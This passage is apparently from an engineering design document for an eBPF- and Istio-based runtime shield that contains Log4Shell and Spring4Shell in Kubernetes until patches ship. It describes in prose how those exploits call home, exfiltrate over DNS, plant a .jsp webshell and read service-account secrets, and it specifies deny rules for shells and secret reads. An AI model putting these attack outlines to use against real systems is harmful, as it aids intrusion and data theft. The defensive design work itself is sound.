**Proposed "universal guard" = one policy, two neutral layers, optional plugins**
- **One `RuntimeShield` policy** per CVE. The operator turns it into rules for each layer below.
- **Layer 1 (any language):** the Envoy sidecar handles L7 input filtering and egress hosts.
- **Layer 2 (any language):** the eBPF node guard handles exec, connect and file rules. It's the one layer an attacker inside the app can't switch off.
- **Optional plugin (per language):** a mutating webhook injects an in-process agent only when the CVE needs app-level knowledge: `-javaagent` for Java, `sitecustomize.py` for Python, `--require` for Node. It uses the same `ShieldProvider` interface (doc §21), so adding a language doesn't touch layers 1–2.

### 7.2 Gap coverage matrix

| Gap | A · Patch app | B · Istio | C · Java agent | D · eBPF shield |
|---|---|---|---|---|
| Stops the JNDI lookup itself | ✅ | ⚠️ HTTP only, bypassable | ✅ | ❌ |
| DNS-name exfiltration | ✅ | ❌ (needs CoreDNS policy) | ✅ | ❌ |
| Payload via Kafka / non-HTTP | ✅ | ❌ | ✅ | ⚠️ contains steps 3–6 |
| Outbound call to attacker | ✅ | ✅ egress lock | ✅ | ✅ |
| Shell / secret theft after compromise | n/a | ❌ | ❌ (attacker can disable it) | ✅ (kernel, out of the app's reach) |
| No restart needed | ❌ | ✅ | ✅ hot attach | ✅ |
| Works for any language / CVE class | — | HTTP only | Java only | ✅ any process |

**Recommended for Log4Shell:** on day 0, turn on **B** (Istio filter + egress lock) and **D** (eBPF shield) together, since neither needs a restart. Hot-attach **C** once it passes validation to close the DNS and Kafka gaps. Ship **A** in the next release, then retire B, C and D for this CVE.

---

## 8. Component reference

| # | Component | Plane | Role in this flow |
|---|---|---|---|
| 1 | Inventory + discovery engine | Intelligence | SBOM/CVE correlation, reachability ladder, service-graph mapping |
| 2 | Exposure probe runner + callback listener | Intelligence | Proves external exploitability across paths e1–e4 |
| 3 | AI shield generation engine | Intelligence | Analysis, feasibility, behaviour profile, rule generation, gap tests |
| 4 | Validation engine (VM + kind) | Intelligence | Full test suite, probe, perf, chaos; destroyed after |
| 5 | Shield API + metadata DB | Control | Stores proposals, evidence, status |
| 6 | Human approver | Control | Approves exact digest + scope |
| 7 | Signing service (Cosign + KMS) | Control | Signs the deployment authorization; isolated |
| 8 | OCI registry (ORAS) | Control | Digest-pinned shield artifacts |
| 9 | Operator + CRDs | Control | Canary rollout, per-node assignments, rollback |
| 10 | Node agent (DaemonSet) | Enforcement | Resolve cgroups, verify, load maps, reconcile, collect events |
| 11 | Shared BPF programs + maps | Enforcement | Live allow/deny decisions |
| 12 | Event collector + observability | Enforcement | Ring buffer → Prometheus/Loki; request correlation in user space |
| 13 | Istio sidecar / WAF (layer B) | Complementary | L7 input filter, egress lock |
| 14 | Per-language agent (layer C) | Complementary | In-process bug-specific patch |

---

## 9. Open questions

1. **Unconnected UDP:** DNS without `connect()` goes through `cgroup/sendmsg4/6`, not `connect4`. Should the MVP add those hooks? The doc's hook list doesn't include them yet.
2. **Service-account token:** does `order-service` legitimately read its SA token (for example, to call the K8s API)? If so, the file rule must allow it, and K8s RBAC becomes the control instead.
3. **In-cluster CIDR allow:** allowing `10.0.0.0/8` also lets a **compromised in-cluster pod** act as the attacker's LDAP server. Is that acceptable for the MVP, or should we narrow it to namespaces?
4. **GKE BPF LSM:** does the GKE node image have BPF LSM enabled (`cat /sys/kernel/security/lsm` lists `bpf`)? Without it, steps 5 and 6 can't be blocked, and only network blocking (cgroup hooks) remains.

---

## 10. If you meant Spring4Shell (CVE-2022-22965)

Spring4Shell is a **better** fit for eBPF. The classic exploit abuses `class.module.classLoader` to make Tomcat **write a `.jsp` webshell** into its web folder, then calls that file to run commands. Both actions go through the kernel:
- **File write** under `webapps/ROOT/*.jsp` → `lsm/file_open` (write mode) → `EACCES`. The webshell is never created.
- **Command execution** from the webshell → `lsm/bprm_check_security` → `EPERM`

The rest of the pipeline is identical; only the Stage 3 rules change.

---

## 11. Key takeaway

> The shield doesn't fix Log4j. It locks the doors the exploit needs next (call home, start a shell, read secrets), so the bug fires but the attack goes nowhere until the patch ships. Layer an Istio filter and a Java agent on top to close the gaps the kernel can't see.

---

## 12. Decision log

Changes made to the original doc's design during review:

| # | Topic | Original doc | Decision |
|---|---|---|---|
| 1 | Reachability | "Correlate affected builds and workload state" | Explicit 4-level ladder: Present → Loaded → Reachable → Exploitable |
| 2 | Exposure verification | Not covered | **New Stage 2b:** safe external probe with a self-hosted callback listener, across all paths (direct, upstream, async/Kafka, downstream/stored data) |
| 3 | Validation environment | Disposable VMs | **Disposable VM running a multi-node kind cluster** + the full automated test suite; 2–3 VM k3s only for per-node crash tests (Type B / agent releases) |
| 4 | Rollout | Canary 1/10/25/50/100% | **Canary kept**, with a **1-hour hold per step** and health gates; prod audit runs in parallel with validation; holds can be shortened for KEV CVEs |
| 5 | Rule-building | Observed behaviour | **Behaviour profile** = 90-day Grafana summary + AI code/dependency scan + eBPF audit; predicted-but-unseen items become targeted tests |
| 6 | Allowlist vs denylist | Implicit allowlist | **Hybrid:** coarse network allowlist (in-cluster + partners, block the internet), denylists for exec and files |
| 7 | Request context in events | Not covered | Kernel can't see it; **user-space correlation** via Istio access logs, thread ID → trace ID, or WAF request ID |
| 8 | Language-neutral guard | ShieldProvider interface | Envoy + eBPF as neutral layers; seccomp-notify and LD_PRELOAD rejected as security boundaries; per-language agents as optional plugins |
